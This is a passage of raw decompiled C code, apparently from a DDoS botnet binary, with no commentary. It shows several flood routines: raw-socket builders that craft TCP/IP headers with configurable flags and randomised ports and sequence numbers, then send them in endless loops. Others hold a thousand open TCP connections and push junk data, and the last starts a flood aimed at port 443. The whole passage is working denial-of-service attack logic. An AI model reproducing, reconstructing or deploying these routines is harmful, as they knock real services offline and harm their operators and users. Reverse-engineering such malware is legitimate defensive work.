            pbVar25[0x21] = bVar23;
          }
          FUN_00033a48(pbVar25 + 0x28,local_40);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar20 = local_2c[0] * 0x18 + param_2;
            iVar26 = *(int *)(iVar12 + local_2c[0] * 4);
            if (*(byte *)(iVar20 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar20 + 0x10);
              uVar22 = FUN_00033818();
              uVar22 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar22 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar26 + 0x10) =
                   uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                   uVar22 * 0x1000000;
            }
            if (iVar18 == -1) {
              uVar21 = FUN_00033818();
              *(undefined4 *)(iVar26 + 0xc) = uVar21;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar11 = FUN_00033818();
              *(undefined2 *)(iVar26 + 4) = uVar11;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar11 = FUN_00033818();
              *(undefined2 *)(iVar26 + 0x14) = uVar11;
            }
            if ((uVar15 & 0xffff) == 0xffff) {
              uVar11 = FUN_00033818();
              *(undefined2 *)(iVar26 + 0x16) = uVar11;
            }
            if (uVar16 == 0xffff) {
              uVar21 = FUN_00033818();
              *(undefined4 *)(iVar26 + 0x18) = uVar21;
            }
            if (iVar17 == 0xffff) {
              uVar21 = FUN_00033818();
              *(undefined4 *)(iVar26 + 0x1c) = uVar21;
            }
            if (cVar10 != '\0') {
              FUN_00033a48(iVar26 + 0x28,local_40);
            }
            *(undefined2 *)(iVar26 + 10) = 0;
            uVar11 = FUN_0001621c(iVar26,0x14);
            *(undefined2 *)(iVar26 + 10) = uVar11;
            *(undefined2 *)(iVar26 + 0x24) = 0;
            uVar11 = FUN_0001626c(iVar26,iVar26 + 0x14,
                                  (local_88 + 0x140000U) * 0x100 >> 0x10 |
                                  local_88 + 0x140000U >> 0x18,local_40 + 0x14);
            *(undefined2 *)(iVar26 + 0x24) = uVar11;
            iVar20 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar20 + 2) = *(undefined2 *)(iVar26 + 0x16);
            FUN_00049dec(iVar19,iVar26,local_40 + 0x28,0x4000,iVar20,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_0004ce30(iVar19);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00012d04 @ 00012d04
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_00012d04(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  undefined4 uVar20;
  uint uVar21;
  uint uVar22;
  byte *pbVar23;
  int iVar24;
  int local_2c [2];
  
  iVar11 = FUN_0004aa7c(param_1,4);
  bVar1 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar12 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar3 = FUN_0000b7d0(param_3,param_4,5,1);
  uVar13 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar14 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar15 = FUN_0000b7d0(param_3,param_4,0x11,0xffff);
  iVar16 = FUN_0000b7d0(param_3,param_4,0x12,0);
  bVar4 = FUN_0000b7d0(param_3,param_4,0xb,0);
  bVar5 = FUN_0000b7d0(param_3,param_4,0xc,0);
  bVar6 = FUN_0000b7d0(param_3,param_4,0xd,0);
  bVar7 = FUN_0000b7d0(param_3,param_4,0xe,0);
  bVar8 = FUN_0000b7d0(param_3,param_4,0xf,1);
  bVar9 = FUN_0000b7d0(param_3,param_4,0x10,0);
  iVar17 = FUN_0000b764(param_3,param_4,0x19,*DAT_000133cc);
  if ((iVar11 != 0) && (iVar18 = FUN_00049ebc(2,3,6), iVar18 != -1)) {
    local_2c[0] = 1;
    iVar19 = FUN_00049e74(iVar18,0,3,local_2c,4);
    if (iVar19 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar19 = local_2c[0];
          uVar20 = FUN_0004aa7c(0x80,1);
          *(undefined4 *)(iVar11 + iVar19 * 4) = uVar20;
          pbVar23 = *(byte **)(iVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          pbVar23[9] = 6;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          if (cVar3 != '\0') {
            pbVar23[6] = 0x40;
            pbVar23[7] = 0;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar20 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar20;
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          *(uint *)(pbVar23 + 0x18) =
               (uVar15 & 0xff0000) >> 8 | uVar15 >> 0x18 | (uVar15 & 0xff00) << 8 | uVar15 << 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          uVar10 = FUN_00033818();
          *(undefined2 *)(pbVar23 + 0x22) = uVar10;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar21 = FUN_00033818();
          iVar19 = ((uVar21 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar19 >> 8) | (ushort)(byte)((uint)iVar19 >> 0x18);
          pbVar23[0x2d] = 2;
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          uVar20 = FUN_00033818();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar20;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar19 = local_2c[0] * 0x18 + param_2;
            iVar24 = *(int *)(iVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar19 + 0x14) < 0x20) {
              uVar22 = *(uint *)(iVar19 + 0x10);
              uVar21 = FUN_00033818();
              uVar21 = (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                       uVar22 << 0x18) + (uVar21 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar24 + 0x10) =
                   uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                   uVar21 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar20 = FUN_00033818();
              *(undefined4 *)(iVar24 + 0xc) = uVar20;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = FUN_00033818();
              *(undefined2 *)(iVar24 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = FUN_00033818();
              *(undefined2 *)(iVar24 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = FUN_00033818();
              *(undefined2 *)(iVar24 + 0x16) = uVar10;
            }
            if (uVar15 == 0xffff) {
              uVar20 = FUN_00033818();
              *(undefined4 *)(iVar24 + 0x18) = uVar20;
            }
            if (iVar16 == 0xffff) {
              uVar20 = FUN_00033818();
              *(undefined4 *)(iVar24 + 0x1c) = uVar20;
            }
            if (bVar4 != 0) {
              uVar10 = FUN_00033818();
              *(undefined2 *)(iVar24 + 0x26) = uVar10;
            }
            *(undefined2 *)(iVar24 + 10) = 0;
            uVar10 = FUN_0001621c(iVar24,0x14);
            *(undefined2 *)(iVar24 + 10) = uVar10;
            *(undefined2 *)(iVar24 + 0x24) = 0;
            uVar10 = FUN_0001626c(iVar24,iVar24 + 0x14,0x2800,0x28);
            *(undefined2 *)(iVar24 + 0x24) = uVar10;
            iVar19 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar19 + 2) = *(undefined2 *)(iVar24 + 0x16);
            FUN_00049dec(iVar18,iVar24,0x3c,0x4000,iVar19,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_0004ce30(iVar18);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000133d0 @ 000133d0
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_000133d0(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  undefined2 uVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  undefined4 uVar21;
  uint uVar22;
  byte extraout_r3;
  byte bVar23;
  uint uVar24;
  byte *pbVar25;
  int iVar26;
  int local_88;
  int local_40;
  int local_2c [2];
  
  iVar12 = FUN_0004aa7c(param_1,4);
  bVar1 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar13 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar3 = FUN_0000b7d0(param_3,param_4,5,0);
  uVar14 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar15 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar16 = FUN_0000b7d0(param_3,param_4,0x11,0xffff);
  iVar17 = FUN_0000b7d0(param_3,param_4,0x12,0xffff);
  bVar4 = FUN_0000b7d0(param_3,param_4,0xb,0);
  bVar5 = FUN_0000b7d0(param_3,param_4,0xc,1);
  bVar6 = FUN_0000b7d0(param_3,param_4,0xd,0);
  bVar7 = FUN_0000b7d0(param_3,param_4,0xe,0);
  bVar8 = FUN_0000b7d0(param_3,param_4,0xf,0);
  bVar9 = FUN_0000b7d0(param_3,param_4,0x10,0);
  local_40 = FUN_0000b7d0(param_3,param_4,0,0x200);
  if (local_40 < 1) {
    local_40 = 1;
  }
  else if (0x578 < local_40) {
    local_40 = 0x578;
  }
  cVar10 = FUN_0000b7d0(param_3,param_4,1,1);
  iVar18 = FUN_0000b764(param_3,param_4,0x19,*DAT_00013b18);
  if ((iVar12 != 0) && (iVar19 = FUN_00049ebc(2,3,6), iVar19 != -1)) {
    local_2c[0] = 1;
    iVar20 = FUN_00049e74(iVar19,0,3,local_2c,4);
    if (iVar20 != -1) {
      local_2c[0] = 0;
      if (param_1 == 0) {
        local_88 = local_40 << 0x10;
      }
      else {
        local_88 = local_40 * 0x10000;
        do {
          iVar20 = local_2c[0];
          uVar21 = FUN_0004aa7c(0x5e6,1);
          *(undefined4 *)(iVar12 + iVar20 * 4) = uVar21;
          pbVar25 = *(byte **)(iVar12 + local_2c[0] * 4);
          *pbVar25 = *pbVar25 & 0x4f | 0x40;
          *pbVar25 = *pbVar25 & 0xf5 | 5;
          pbVar25[1] = bVar1;
          pbVar25[8] = bVar2;
          pbVar25[9] = 6;
          *(int *)(pbVar25 + 0xc) = iVar18;
          uVar21 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          if (cVar3 != '\0') {
            pbVar25[6] = 0x40;
            pbVar25[7] = 0;
          }
          *(ushort *)(pbVar25 + 2) =
               (ushort)((uint)((local_88 + 0x280000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(local_88 + 0x280000) >> 0x18);
          *(ushort *)(pbVar25 + 4) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(undefined4 *)(pbVar25 + 0x10) = uVar21;
          *(ushort *)(pbVar25 + 0x14) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar25[0x20] = pbVar25[0x20] & 0x5f | 0x50;
          pbVar25[0x21] = pbVar25[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar25 + 0x18) =
               (uVar16 & 0xff0000) >> 8 | uVar16 >> 0x18 | (uVar16 & 0xff00) << 8 | uVar16 << 0x18;
          *(ushort *)(pbVar25 + 0x16) =
               (ushort)(((uVar15 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar15 >> 8);
          pbVar25[0x21] = pbVar25[0x21] & 0xef | (bVar5 & 1) << 4;
          pbVar25[0x21] = pbVar25[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar25[0x21] = pbVar25[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar25[0x21] = pbVar25[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar25[0x21] = bVar9 & 1 | pbVar25[0x21] & 0xfe;
          uVar11 = FUN_00033818();
          *(undefined2 *)(pbVar25 + 0x22) = uVar11;
          uVar11 = FUN_00033818();
          bVar23 = extraout_r3;
          if (bVar6 != 0) {
            bVar23 = pbVar25[0x21] | 8;
          }
          *(undefined2 *)(pbVar25 + 0x22) = uVar11;
          if (bVar6 != 0) {
            pbVar25[0x21] = bVar23;
          }
          FUN_00033a48(pbVar25 + 0x28,local_40);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar20 = local_2c[0] * 0x18 + param_2;
            iVar26 = *(int *)(iVar12 + local_2c[0] * 4);
            if (*(byte *)(iVar20 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar20 + 0x10);
              uVar22 = FUN_00033818();
              uVar22 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar22 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar26 + 0x10) =
                   uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                   uVar22 * 0x1000000;
            }
            if (iVar18 == -1) {
              uVar21 = FUN_00033818();
              *(undefined4 *)(iVar26 + 0xc) = uVar21;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar11 = FUN_00033818();
              *(undefined2 *)(iVar26 + 4) = uVar11;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar11 = FUN_00033818();
              *(undefined2 *)(iVar26 + 0x14) = uVar11;
            }
            if ((uVar15 & 0xffff) == 0xffff) {
              uVar11 = FUN_00033818();
              *(undefined2 *)(iVar26 + 0x16) = uVar11;
            }
            if (uVar16 == 0xffff) {
              uVar21 = FUN_00033818();
              *(undefined4 *)(iVar26 + 0x18) = uVar21;
            }
            if (iVar17 == 0xffff) {
              uVar21 = FUN_00033818();
              *(undefined4 *)(iVar26 + 0x1c) = uVar21;
            }
            if (cVar10 != '\0') {
              FUN_00033a48(iVar26 + 0x28,local_40);
            }
            *(undefined2 *)(iVar26 + 10) = 0;
            uVar11 = FUN_0001621c(iVar26,0x14);
            *(undefined2 *)(iVar26 + 10) = uVar11;
            *(undefined2 *)(iVar26 + 0x24) = 0;
            uVar11 = FUN_0001626c(iVar26,iVar26 + 0x14,
                                  (local_88 + 0x140000U) * 0x100 >> 0x10 |
                                  local_88 + 0x140000U >> 0x18,local_40 + 0x14);
            *(undefined2 *)(iVar26 + 0x24) = uVar11;
            iVar20 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar20 + 2) = *(undefined2 *)(iVar26 + 0x16);
            FUN_00049dec(iVar19,iVar26,local_40 + 0x28,0x4000,iVar20,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_0004ce30(iVar19);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00013b1c @ 00013b1c
// ---------------------------------------------------------

void FUN_00013b1c(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  int iVar6;
  uint *puVar7;
  uint *puVar8;
  int extraout_r1;
  uint uVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  uint local_2fa0 [2998];
  uint local_c8 [32];
  undefined2 local_48;
  ushort local_46;
  undefined4 local_44;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  cVar1 = FUN_0000b7d0(param_3,param_4,0x1a,1);
  uVar3 = FUN_0000b7d0(param_3,param_4,0,900);
  uVar2 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  iVar4 = FUN_0004aa7c(0x578,1);
  if (iVar4 != 0) {
    if (uVar3 * 0x10000 - 0x10000 >> 0x10 < 0x578) {
      uVar3 = uVar3 & 0xffff;
    }
    else {
      uVar3 = 900;
    }
    local_44 = *(undefined4 *)(param_2 + 0x10);
    local_48 = 2;
    puVar7 = local_2fa0;
    do {
      puVar7[-2] = 0xffffffff;
      puVar7[-1] = 0;
      puVar8 = puVar7 + 3;
      *puVar7 = 0;
      puVar7 = puVar8;
    } while (puVar8 != local_c8 + 2);
    do {
      iVar12 = 0;
      local_30 = 4;
      local_2c[0] = 0;
      puVar7 = local_2fa0;
      do {
        uVar9 = puVar7[-1];
        if (uVar9 == 1) {
          local_c8[0] = 0;
          iVar6 = 4;
          do {
            iVar10 = iVar6;
            *(undefined4 *)(iVar10 + (int)local_c8) = 0;
            iVar6 = iVar10 + 4;
          } while (iVar10 + 4 != 0x80);
          uVar9 = puVar7[-2];
          local_c8[uVar9 >> 5] = local_c8[uVar9 >> 5] | iVar10 + -0x7b << (uVar9 & 0x1f);
          local_34 = 10;
          local_38 = 0;
          iVar6 = FUN_00041df0(uVar9 + iVar10 + -0x7b,0,local_c8,0,&local_38);
          if (iVar6 == 1) {
            FUN_00049a28(uVar9,1,4,local_2c,&local_30);
            if (local_2c[0] == 0) {
              puVar7[-1] = 2;
            }
            else {
              FUN_0004ce30(uVar9);
              *puVar7 = 0;
              puVar7[-1] = 0;
            }
          }
          else {
            if (iVar6 == -1) {
              FUN_0004ce30(uVar9);
              puVar7[-1] = 0;
              *puVar7 = 0;
            }
            uVar11 = *puVar7;
            uVar9 = FUN_000420dc(0);
            if (uVar11 + 5 < uVar9) {
              FUN_0004ce30(puVar7[-2]);
              *puVar7 = 0;
              puVar7[-1] = 0;
            }
          }
        }
        else if (uVar9 == 2) {
          uVar9 = uVar3;
          if (cVar1 != '\0') {
            uVar9 = FUN_00033818();
            uVar9 = uVar9 + (uint)((ulonglong)uVar9 * (ulonglong)DAT_00013f54 >> 0x28) * -800 + 600
                    & 0xffff;
          }
          uVar11 = 0x578;
          if (uVar9 < 0x578) {
            uVar11 = uVar9;
          }
          FUN_00033a48(iVar4,uVar11);
          uVar9 = puVar7[-2];
          iVar6 = FUN_00049d30(uVar9,iVar4,uVar11,0x4000);
          if ((iVar6 == -1) && (piVar5 = (int *)FUN_00042ab8(), *piVar5 != 0xb)) {
            FUN_0004ce30(uVar9);
            *puVar7 = 0;
            puVar7[-1] = 0;
          }
        }
        else if (uVar9 == 0) {
          FUN_0003e4c4(iVar12,param_1);
          local_44 = *(undefined4 *)(extraout_r1 * 0x18 + param_2 + 0x10);
          if (uVar2 == 0xffff) {
            local_46 = FUN_00033818();
          }
          else {
            local_46 = uVar2 >> 8 | uVar2 << 8;
          }
          uVar9 = FUN_00049ebc(2,1,0);
          puVar7[-2] = uVar9;
          if (uVar9 != 0xffffffff) {
            uVar11 = FUN_00041168(uVar9,3,0);
            FUN_00041168(uVar9,4,uVar11 | 0x800);
            piVar5 = (int *)FUN_00042ab8();
            *piVar5 = 0;
            iVar6 = FUN_00049970(uVar9,&local_48,0x10);
            if ((iVar6 == -1) && (*piVar5 == 0x73)) {
              puVar7[-1] = 1;
              uVar9 = FUN_000420dc(0);
              *puVar7 = uVar9;
            }
            else {
              FUN_0004ce30(uVar9);
              *puVar7 = 0;
            }
          }
        }
        iVar12 = iVar12 + 1;
        puVar7 = puVar7 + 3;
      } while (iVar12 != 1000);
    } while( true );
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00013f58 @ 00013f58
// ---------------------------------------------------------

void FUN_00013f58(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  int iVar6;
  uint *puVar7;
  uint *puVar8;
  int extraout_r1;
  uint uVar9;
  int iVar10;
  uint uVar11;
  uint uVar12;
  bool bVar13;
  uint local_2fb4 [2998];
  uint local_dc [32];
  undefined2 local_5c;
  ushort uStack_5a;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined2 local_4c;
  ushort local_4a;
  undefined4 local_48;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  uVar2 = FUN_0000b7d0(param_3,param_4,0,1);
  uVar1 = FUN_0000b7d0(param_3,param_4,7,0x16);
  uVar3 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar3 = uVar3 & 0xffff;
  bVar13 = uVar3 == 0xffff;
  if (bVar13) {
    uVar3 = 0;
  }
  iVar4 = FUN_0004a144(0x5dc);
  if (iVar4 != 0) {
    local_4c = 2;
    FUN_00047be0(iVar4,0,0x5dc);
    puVar7 = local_2fb4;
    do {
      puVar7[-2] = 0xffffffff;
      puVar7[-1] = 0;
      puVar8 = puVar7 + 3;
      *puVar7 = 0;
      puVar7 = puVar8;
    } while (puVar8 != local_dc + 2);
    uVar2 = uVar2 & 0xffff;
    do {
      uVar12 = 0;
      local_30 = 4;
      local_2c[0] = 0;
      puVar7 = local_2fb4;
      do {
        uVar9 = puVar7[-1];
        if (uVar9 == 1) {
          local_dc[0] = 0;
          iVar6 = 4;
          do {
            iVar10 = iVar6;
            *(undefined4 *)(iVar10 + (int)local_dc) = 0;
            iVar6 = iVar10 + 4;
          } while (iVar10 + 4 != 0x80);
          uVar9 = puVar7[-2];
          local_dc[uVar9 >> 5] = local_dc[uVar9 >> 5] | iVar10 + -0x7b << (uVar9 & 0x1f);
          local_38 = 10;
          local_3c = 0;
          iVar6 = FUN_00041df0(uVar9 + iVar10 + -0x7b,0,local_dc,0,&local_3c);
          if (iVar6 == 1) {
            FUN_00049a28(uVar9,1,4,local_2c,&local_30);
            if (local_2c[0] == 0) {
              puVar7[-1] = 2;
            }
            else {
              FUN_0004ce30(uVar9);
              *puVar7 = 0;
              puVar7[-1] = 0;
            }
          }
          else {
            if (iVar6 == -1) {
              FUN_0004ce30(uVar9);
              puVar7[-1] = 0;
              *puVar7 = 0;
            }
            uVar11 = *puVar7;
            uVar9 = FUN_000420dc(0);
            if (uVar11 + 5 < uVar9) {
              FUN_0004ce30(puVar7[-2]);
              *puVar7 = 0;
              puVar7[-1] = 0;
            }
          }
        }
        else if (uVar9 == 2) {
          if (uVar2 == 1) {
            uVar2 = FUN_00033818();
            uVar2 = uVar2 + (uint)((ulonglong)uVar2 * (ulonglong)DAT_0001440c >> 0x29) * -900 + 500
                    & 0xffff;
          }
          if (0x5db < uVar2) {
            uVar2 = 0x5dc;
          }
          FUN_00033a48(iVar4,uVar2);
          uVar9 = puVar7[-2];
          iVar6 = FUN_00049d30(uVar9,iVar4,uVar2,0x4000);
          if ((iVar6 == -1) && (piVar5 = (int *)FUN_00042ab8(), *piVar5 != 0xb)) {
            FUN_0004ce30(uVar9);
            *puVar7 = 0;
            puVar7[-1] = 0;
          }
        }
        else if (uVar9 == 0) {
          FUN_0003e4c4(uVar12,param_1);
          local_48 = *(undefined4 *)(extraout_r1 * 0x18 + param_2 + 0x10);
          if (uVar1 == 0xffff) {
            local_4a = FUN_00033818();
          }
          else {
            local_4a = uVar1 >> 8 | uVar1 << 8;
          }
          uVar9 = FUN_00049ebc(2,1,0);
          puVar7[-2] = uVar9;
          if (uVar9 != 0xffffffff) {
            if (!bVar13) {
              local_34 = 1;
              FUN_00049e74(uVar9,1,2,&local_34,4);
              iVar6 = (uVar3 + (uVar12 & 0x3f)) * 0x10000;
              local_58 = 0;
              local_54 = 0;
              local_50 = 0;
              _local_5c = CONCAT22((ushort)((uint)iVar6 >> 8) | (ushort)(byte)((uint)iVar6 >> 0x18),
                                   2);
              FUN_000498e8(uVar9,&local_5c,0x10);
            }
            uVar11 = FUN_00041168(uVar9,3);
            FUN_00041168(uVar9,4,uVar11 | 0x800);
            piVar5 = (int *)FUN_00042ab8();
            *piVar5 = 0;
            iVar6 = FUN_00049970(uVar9,&local_4c,0x10);
            if ((iVar6 == -1) && (*piVar5 == 0x73)) {
              puVar7[-1] = 1;
              uVar9 = FUN_000420dc(0);
              *puVar7 = uVar9;
            }
            else {
              FUN_0004ce30(uVar9);
              *puVar7 = 0;
            }
          }
        }
        uVar12 = uVar12 + 1;
        puVar7 = puVar7 + 3;
      } while (uVar12 != 1000);
    } while( true );
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00014410 @ 00014410
// ---------------------------------------------------------

void FUN_00014410(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  char *pcVar2;
  undefined4 *puVar3;
  int iVar4;
  int iVar5;
  int *piVar6;
  int iVar7;
  undefined4 uVar8;
  int extraout_r1;
  int iVar9;
  int iVar10;
  char *pcVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  uint uVar16;
  ulonglong uVar17;
  uint local_714;
  undefined1 auStack_708 [1024];
  undefined1 auStack_308 [512];
  uint local_108 [32];
  char acStack_88 [64];
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  if (param_1 != 0) {
    uVar1 = FUN_0000b7d0(param_3,param_4,7,0x1bb);
    iVar14 = uVar1 * 0x10000;
    iVar7 = param_1;
    if (param_1 < 0x80) {
      iVar7 = 0x80;
    }
    uVar16 = 0x1bb;
    if (iVar14 - 0x10000U < 0xfffd0001) {
      uVar16 = uVar1 & 0xffff;
    }
    pcVar2 = (char *)FUN_0000aea8(param_3,param_4,0x29,0);
    puVar3 = (undefined4 *)FUN_0004aa7c(iVar7,4);
    iVar4 = FUN_0004aa7c(iVar7,1);
    iVar5 = FUN_0004aa7c(iVar7,4);
    if ((iVar4 != 0 && puVar3 != (undefined4 *)0x0) && (iVar5 != 0)) {
      iVar9 = 1;
      *puVar3 = 0xffffffff;
      do {
        puVar3[iVar9] = 0xffffffff;
        iVar9 = iVar9 + 1;
      } while (iVar9 != iVar7);
      local_714 = 0;
      do {
        iVar9 = 0;
        iVar15 = 0;
        do {
          while( true ) {
            uVar1 = *(uint *)(iVar9 + (int)puVar3);
            if ((int)uVar1 < 0) {
              if ((pcVar2 == (char *)0x0) || (pcVar11 = pcVar2, *pcVar2 == '\0')) {
                uVar17 = FUN_00033818();
                uVar8 = (undefined4)(uVar17 >> 0x20);
                iVar10 = (int)uVar17 +
                         (uint)((uVar17 & 0xffffffff) * (ulonglong)DAT_00014924 >> 0x22) * -6;
                iVar12 = iVar10 + 6;
                if (iVar12 < 0x3a) {
                  iVar14 = iVar12;
                }
                if (iVar10 + -0x34 < 0 == SBORROW4(iVar12,0x3a)) {
                  iVar14 = 0x3a;
                }
                if (0 < iVar14) {
                  iVar10 = 0;
                  do {
                    uVar1 = FUN_00033818(iVar12,uVar8);
                    uVar8 = (undefined4)((ulonglong)uVar1 * (ulonglong)DAT_00014928);
                    iVar13 = iVar10 + 1;
                    iVar12 = uVar1 + (uint)((ulonglong)uVar1 * (ulonglong)DAT_00014928 >> 0x23) *
                                     -0x1a + 0x61;
                    acStack_88[iVar10] = (char)iVar12;
                    iVar10 = iVar13;
                  } while (iVar13 != iVar14);
                }
                uVar1 = FUN_00033818(iVar12,uVar8);
                FUN_00044878(acStack_88 + iVar14,0x40 - iVar14,DAT_00014930,
                             *(undefined4 *)
